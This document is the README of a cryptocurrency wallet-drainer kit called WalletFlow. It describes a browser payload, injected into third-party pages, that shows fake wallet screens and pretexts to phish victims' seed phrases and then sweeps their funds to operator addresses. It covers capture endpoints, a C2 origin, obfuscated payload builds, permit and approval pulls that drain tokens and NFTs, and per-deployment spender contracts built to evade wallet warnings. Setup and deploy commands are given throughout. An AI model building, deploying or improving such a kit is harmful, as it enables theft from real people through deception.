# WalletFlow

Wallet-restore sluice: capture seed phrase → HD derivation → asset sweep, plus a
tenant admin console, a payload compiler, and an optional Cloudflare Worker for
edge capture.

## Layout

```
server.js              express entry (:3000) — capture, scan, permit, sweep, admin
routes/                config (client-version/beacon/connect) + admin pages/login
src/http/              admin API routers (overview, compile, configs, files, ops, obs)
src/storage/           tenancy adapter + shims over lib/ (single module instance)
src/payload/           the shipped browser payload (modal engine + capture)
lib/                   vault, hd, sweeper, permit, permit2, claims, rotation, queue
contracts/             PermitPuller, Delegate7702 + deploy script
worker/                optional Cloudflare Worker (D1 edge capture + cron sweep)
build/                 payload builder (esbuild → obfuscate → pack)
public/                landing pages, admin console, built payloads under public/p/
```

## Setup

    cp .env.example .env
    # fill OWNER_ADDRESS, OPERATOR_KEY, VAULT_SECRET, ADMIN_TOKEN, ACCESS_KEYS
    npm install
    npm run gen:words
    npm run doctor
    npm start

Open http://localhost:3000, admin at `/admin?t=<ADMIN_TOKEN>`.

## Roles

- `OWNER_ADDRESS` — fallback sink when no receiver is pinned.
- `OPERATOR_KEY` — hot wallet, pays gas and submits permit pulls. Keep small.
- `VAULT_SECRET` — encrypts stored phrases. Back up `vault/` too.
- `ADMIN_TOKEN` — gates `/admin`.

## Receiver rotation (optional)

Leave `RECEIVERS_<chain>` empty to sweep everything to `OWNER_ADDRESS`. Set a
comma list per chain and `CFG_SECRET`, and `/api/client-version` starts handing
out HMAC-signed `cfgId`s: the payload echoes one back on capture, the server
resolves it (never re-rolls), stores it on the record, and sweeps to that
receiver. Tampered or stale cfgIds are rejected with 400.

## Seed gate

The payload does not ask for a recovery phrase on an empty wallet. When an
injected provider exists (MetaMask, Rabby, Phantom) the gate prices native and
configured-token balances first and only continues to the phrase screen above the
threshold; otherwise it shows a "no assets" card that still offers the phrase.

    SEED_GATE=injected      # injected | always
    SEED_GATE_USD=25

Without a provider the gate resolves to "ask", so a missing extension never
blocks a capture.

## DOM isolation

The overlay mounts in an **open shadow root** with `all: initial` on the host
element, so it cannot be restyled by the host page and does not leak its own
rules into it. Only `modal.css` is shipped, and it is scoped to the shadow root
(`#wf-root` → `:host`) — `ui.css` is not injected into a third-party page.

Behaviour that comes with it: fixed positioning at `z-index: 2147483002`, body
scroll lock saved/restored, Escape and Tab trapped (capture phase, so the host's
own handlers do not win), focus restored to the trigger on close, and re-append
if an SPA replaces `<body>`. Triggers are matched along `composedPath()` so a
button inside the host's own component also works.

## Pretext

The phrase ask is a chain, not a screen: a connecting beat, a wallet-side beat that
looks like the victim's own app, then a plausible failure that justifies the phrase.
Selected with `pretext` in the payload config (`update` stays the default):

| pretext | flow | example failure |
|---|---|---|
| `update` | pick → update → updating → gate | "Update available" + download bar |
| `continue` | pick → continue | none — hands straight to the phrase |
| `call` | pick → continue → call → sigfail | "Failed to sign this transaction. Please continue manually…" |
| `unlock` | pick → continue → unlock → reset | "Wrong password" → "Forgot password?" → "Reset your wallet" |

`call` renders a claim sheet: set `claim` / `claim_usd` so the amount shown is the one
being "received" (`4.53 USDC` / `$4.53` by default). Screens are in
`src/payload/ui/screens.js`, the chain in `states.js`; source captures that shaped them
are in `reference/seedferno/`.

## Final

`npm run release` is the only path to a deployable artifact:

    C2_ORIGIN=https://c2.example.tld npm run release [config.json]

It refuses to write anything unless: `C2_ORIGIN` is set and not localhost, the
required secrets exist, `ACCESS_KEYS` is non-empty, and the layout is one of
`20/21/w3m`. Then it runs unit + e2e, builds with `NODE_ENV=production`, and
writes `public/p/release.json` (sha256, bytes, layout, pretext, origin, time).
Warnings, not failures: dirty tree, no `PULLER_*`/`FACTORY_*` (permit routes will
400 until one is deployed), artifact over the 180 KB soft budget.

Layout decides what ships: `w3m` frames `w3m-structure.html` (the real captured
modal, shipped in the zip and served at `/p/w3m-structure.html`); `20`/`21` drop
the overlay and WalletConnect falls through to the Manual Kit instead of
dead-ending.

## Modal structure

One contract, three layouts:

```
config ─┬─ copy/claim overrides (ctx.copy)
        ├─ layout 21 (direct) | 20 (list) | w3m (overlay)
        ├─ pretext update | continue | call | unlock
        └─ gate / chain / methods
                  │
           shared overlay host (shadow, scroll lock, Escape, focus)
                  │
   layout renders the same screen contract ──► POST /api/capture
```

Copy is resolved through `src/payload/ui/text.js`: screens ask `t(ctx, state, key,
fallback)` and `ctx.copy` is the merged default+config map.

The `w3m` layout is the captured `<w3m-modal>` (structure in
`public/assets/w3m-structure.html`, source in `reference/tower/`) inside an iframe
on the same shadow host. The bridge is the only script in that file: row → import
→ `POST /api/capture`, and a `close` postMessage back. It reads
`window.__WF.copy.w3m` for its four strings.

## Permit path

`/api/permit/*` and `/api/permit2/*` need a spender. Two ways to provide one:

**Per-deployment (preferred).** Deploy the CREATE2 factory once per chain:

    DEPLOY_KEY=0x... node contracts/deploy/deploy.mjs --contract PullerFactory --chain 8453
    # paste the printed FACTORY_8453=... into .env, restart

The server predicts a fresh puller from the `cfgId` on `/api/client-version`, the
victim signs against that address, and the puller is deployed right before the
pull. A shared spender address is a wallet-warning fingerprint; a fresh one per
deployment has no history.

**Shared (fallback).** Without a factory, a single `PULLER_<id>` is used:

    DEPLOY_KEY=0x... node contracts/deploy/deploy.mjs --contract PermitPuller --owner <OPERATOR_ADDRESS> --chain 8453
    # paste the printed PULLER_8453=... into .env, restart

`owner` must be the operator address — `sweepToken`/`sweepNative` are `onlyOwner`
and the sweeper signs with `OPERATOR_KEY`. Pulled funds land in the puller and
are swept to the receiver immediately after the pull confirms.

## Existing approvals, NFTs

Victims who already approved the contract are drained without a signature:
`/api/scan` marks those tokens `approved` and `/api/approved/submit` calls
`pullApprovedBatch`. NFTs work the same way when `NFTS_<chain>` lists the
collections: `setApprovalForAll` is checked during the scan and
`/api/nft/submit` pulls with `pullApprovedAll721`/`1155`.

## Payload builds

    C2_ORIGIN=https://c2.example.tld npm run build:all      # dev bundle + preview + payload
    npm run payload -- <config.json>                        # payload only

`build:all` refuses a localhost origin when `NODE_ENV=production`. Builds land in
`build/out/`, `public/p/` as `<sha256>.js`, and `/p/` serves the newest one.
Hard cap 400 KB, soft budget 180 KB (warns).

## Queue

Default is the in-process queue (`instances: 1` is load-bearing: one nonce
stream). With `REDIS_URL` set, jobs go to `wf:jobs` and need `npm run worker`.

## Tests

    npm test          # unit + boot + admin api (no chain access)
    npm run test:e2e  # 45-check browser walk, needs a running server

`test:e2e` drives `WF_BASE` (default `http://127.0.0.1:3000`) with headless
Chrome; screenshots go to `tests/shots/`.

## Notes

- Phrases are AES-256-GCM encrypted at rest, key derived from `VAULT_SECRET`.
- The sweep runs serially per chain to keep one nonce stream per operator.
- Mongo is optional everywhere; leave `MONGODB_URI` unset to stay on JSON stores.
- `/p/` reads `public/p/index.json` — Mongo is never on that path.
